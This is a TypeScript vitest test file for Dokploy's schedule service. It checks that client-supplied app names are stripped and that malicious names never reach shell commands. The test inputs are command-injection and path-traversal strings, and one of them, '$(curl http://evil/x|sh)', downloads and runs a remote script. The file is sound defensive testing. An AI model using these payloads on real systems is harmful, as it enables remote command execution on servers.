import {
	createScheduleSchema,
	updateScheduleSchema,
} from "@dokploy/server/db/schema/schedule";
import {
	createSchedule,
	deleteSchedule,
	getScheduleDirectory,
	updateSchedule,
} from "@dokploy/server/services/schedule";
import * as execProcess from "@dokploy/server/utils/process/execAsync";
import { beforeEach, describe, expect, it, vi } from "vitest";

const dbState = vi.hoisted(() => ({
	row: {} as Record<string, unknown>,
}));

vi.mock("@dokploy/server/db", () => {
	const returning = () => Promise.resolve([dbState.row]);
	return {
		db: {
			insert: vi.fn(() => ({ values: () => ({ returning }) })),
			update: vi.fn(() => ({
				set: () => ({ where: () => ({ returning }) }),
			})),
			delete: vi.fn(() => ({ where: () => Promise.resolve([{}]) })),
			query: {
				schedules: {
					findFirst: vi.fn(() => Promise.resolve(dbState.row)),
				},
			},
		},
	};
});

vi.mock("@dokploy/server/utils/process/execAsync", () => ({
	execAsync: vi.fn(),
	execAsyncRemote: vi.fn(),
}));

const MALICIOUS_APP_NAMES = [
	"x;touch /tmp/pwned;#",
	"$(id)",
	"`id`",
	"a b",
	"x|sh",
	"x&&id",
	"../../etc",
	"..",
	".",
	"",
];

const baseSchedule = {
	scheduleId: "sched-1",
	name: "test",
	cronExpression: "* * * * *",
	command: "echo",
	script: "echo hello",
	serverId: null,
	applicationId: null,
	composeId: null,
	organizationId: "org-1",
};

describe("schedule appName is not client-controlled", () => {
	it("strips appName from createScheduleSchema input", () => {
		const parsed = createScheduleSchema.parse({
			...baseSchedule,
			scheduleType: "dokploy-server",
			appName: "x;touch /tmp/pwned;#",
		});
		expect(parsed).not.toHaveProperty("appName");
	});

	it("strips appName from updateScheduleSchema input", () => {
		const parsed = updateScheduleSchema.parse({
			...baseSchedule,
			scheduleType: "dokploy-server",
			appName: "$(curl http://evil/x|sh)",
		});
		expect(parsed).not.toHaveProperty("appName");
	});
});

describe("getScheduleDirectory", () => {
	it.each(MALICIOUS_APP_NAMES)("rejects %j", (appName) => {
		expect(() =>
			getScheduleDirectory("/etc/dokploy/schedules", appName),
		).toThrow();
	});

	it("accepts a generated app name", () => {
		expect(
			getScheduleDirectory(
				"/etc/dokploy/schedules",
				"schedule-parse-open-source-pixel-abc123",
			),
		).toBe("/etc/dokploy/schedules/schedule-parse-open-source-pixel-abc123");
	});
});

describe("schedule shell commands", () => {
	beforeEach(() => {
		vi.mocked(execProcess.execAsync).mockReset();
		vi.mocked(execProcess.execAsyncRemote).mockReset();
	});

	it.each(MALICIOUS_APP_NAMES)(
		"never runs the script setup with a stored appName of %j",
		async (appName) => {
			dbState.row = {
				...baseSchedule,
				scheduleType: "dokploy-server",
				appName,
			};
			await expect(createSchedule(baseSchedule as any)).rejects.toThrow();
			await expect(
				updateSchedule({ ...baseSchedule, scheduleType: "server" } as any),
			).rejects.toThrow();
			expect(execProcess.execAsync).not.toHaveBeenCalled();
			expect(execProcess.execAsyncRemote).not.toHaveBeenCalled();
		},
	);

	it("quotes paths when writing the script for a valid appName", async () => {
		dbState.row = {
			...baseSchedule,
			scheduleType: "dokploy-server",
			appName: "schedule-valid-abc123",
		};
		await createSchedule(baseSchedule as any);
		expect(execProcess.execAsync).toHaveBeenCalledTimes(1);
		const script = vi.mocked(execProcess.execAsync).mock.calls[0]?.[0] ?? "";
		expect(script).toMatch(/mkdir -p \S*schedule-valid-abc123/);
		expect(script).toContain("schedule-valid-abc123/script.sh");
	});

	it.each(MALICIOUS_APP_NAMES)(
		"does not shell out to rm when deleting a schedule with a stored appName of %j",
		async (appName) => {
			dbState.row = { ...baseSchedule, scheduleType: "application", appName };
			await expect(deleteSchedule("sched-1")).resolves.toBe(true);
			expect(execProcess.execAsync).not.toHaveBeenCalled();
			expect(execProcess.execAsyncRemote).not.toHaveBeenCalled();
		},
	);

	it("removes the schedule directory for a valid appName", async () => {
		dbState.row = {
			...baseSchedule,
			scheduleType: "application",
			appName: "schedule-valid-abc123",
		};
		await deleteSchedule("sched-1");
		expect(execProcess.execAsync).toHaveBeenCalledWith(
			expect.stringMatching(/^rm -rf \S*\/schedules\/schedule-valid-abc123$/),
		);
	});
});
